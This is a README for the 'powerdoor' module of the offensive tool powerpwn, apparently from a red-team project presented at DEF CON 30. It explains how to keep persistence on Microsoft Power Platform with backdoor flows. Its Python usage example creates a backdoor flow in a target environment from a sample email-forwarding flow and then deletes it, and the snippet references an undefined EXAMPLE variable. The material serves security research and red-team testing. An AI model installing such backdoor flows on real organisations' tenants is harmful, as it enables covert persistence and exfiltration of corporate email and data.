# Description

Maintain persistency on Power Platform by installing an automation factory that creates, executes and deletes arbitrary commands.

This capability was first presented at [DEFCON30](https://forum.defcon.org/node/242003):

[![DEF CON 30 - Michael Bargury - Low Code High Risk - Enterprise Domination via Low Code Abuse](https://img.youtube.com/vi/D3A62Rzozq4/0.jpg)](https://www.youtube.com/watch?v=D3A62Rzozq4&t=1474s)

Inspired by a 2020 APT-related incident ([Microsoft DART report](https://www.microsoft.com/en-us/security/blog/wp-content/uploads/2020/03/then-there-were-six.pdf), [Analysis focused on Power Automate](https://www.zenity.io/hackers-abuse-low-code-platforms-and-turn-them-against-their-owners/)):
> Threat actors create rules in the company's IT environment to automate data exfiltration to a third-party cloud storage solution.

# Usage

```python
from powerpwn.powerdoor.backdoor_flow import BackdoorFlow
from powerpwn.powerdoor.samples.forward_email_backdoor_flow import SAMPLE_FLOW
POST_URL = ""
factory = BackdoorFlow(post_url=POST_URL)

flow = factory.create_flow(
    environment_id=SAMPLE_FLOW["environment"], 
    flow_display_name=SAMPLE_FLOW["flowDisplayName"], 
    flow_definition=SAMPLE_FLOW["flowDefinition"], 
    flow_state=SAMPLE_FLOW["flowState"], 
    connection_references=EXAMPLE["connectionReferences"]
)

factory.delete_flow(environment_id=SAMPLE_FLOW["environment"], flow_id=flow["name"])
```
